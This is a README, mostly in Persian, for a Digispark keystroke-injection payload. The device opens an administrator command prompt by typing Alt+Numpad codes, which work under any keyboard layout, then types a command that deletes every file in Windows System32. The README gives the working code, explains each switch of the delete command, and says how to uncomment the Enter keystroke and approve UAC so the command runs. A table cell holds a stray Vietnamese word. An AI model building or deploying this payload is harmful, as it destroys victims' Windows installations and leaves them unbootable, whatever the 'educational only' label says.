# DeleteSystem32_AnyLanguage.ino

> ⛔ **DESTRUCTIVE — EDUCATIONAL USE ONLY. TEST ON A VM.**
> Types a System32 delete command inside an **admin CMD** window — works on **any** keyboard language.
> Windows will not boot if the command is executed.

پی‌لود دیجی‌اسپارک که دستور پاک‌سازی `System32` را داخل یک پنجره‌ی **cmd با دسترسی ادمین** تایپ می‌کند — **مستقل از زبان کیبورد**.

---

## 🎯 کاری که انجام می‌دهد

1. `Win + R` → باز شدن Run
2. تایپ `CMD` با **Alt+Numpad ASCII codes** (مستقل از زبان)
3. `Ctrl + Shift + Enter` → cmd با دسترسی ادمین
4. UAC → ⚠️ باید دستی تأیید شود
5. تایپ دستور: `DEL /F /S /Q /A C:\WINDOWS\SYSTEM32\*.*`
6. ⛔ **Enter کامنت شده** — برای اجرای واقعی باید uncomment شود

---

## 🌍 چرا «AnyLanguage»؟

همه‌ی کاراکترها با Alt Code روی Numpad تایپ می‌شوند — مستقل از زبان کیبورد (فارسی، عربی، آلمانی و...).

> ⚠️ **NumLock باید روشن باشد.**
> ⏱️ تایپ ~۳۵ کاراکتر چند ثانیه طول می‌کشد.

---

## 🛡️ وضعیت اجرا (SAFE MODE)

این نسخه در حالت **ایمن** کامیت شده — دستور تایپ می‌شود ولی **اجرا نمی‌شود**:

```cpp
typeAsciiString("DEL /F /S /Q /A C:\\WINDOWS\\SYSTEM32\\*.*");
DigiKeyboard.delay(500);

// ⛔ TO EXECUTE: uncomment the line below (this Enter runs the command!)
// DigiKeyboard.sendKeyStroke(KEY_ENTER);
```

### برای فعال‌سازی واقعی

کامنت `//` بالای `sendKeyStroke(KEY_ENTER)` را بردار و دوباره فلش کن.
همچنین باید روی پنجره‌ی **UAC** هم Yes بزنی.

---

## 📖 توضیح دستور

```
DEL /F /S /Q /A C:\WINDOWS\SYSTEM32\*.*
```

| سوئیچ | کار |
|-------|------|
| `/F` | حذف فایل‌های read-only |
| `/S` | حذف در همه‌ی زیرپوشه‌ها |
| `/Q` | بدون hỏi |
| `/A` | همه‌ی اتریبیوت‌ها (hidden/system هم) |
| `*.*` | همه‌ی فایل‌ها |

---

## 📚 فایل‌های مرتبط

- `DeleteSystem32/` — نسخه‌ی English-only
- `AdminCmd_AnyLanguage/` — پی‌لود غیرمخرب cmd ادمین (برای تست امن)
- `DIGIKEYBOARD_GUIDE.md` — راهنمای کامل DigiKeyboard

---

**فقط برای آموزش — استفاده‌ی غیرمجاز غیرقانونی است**
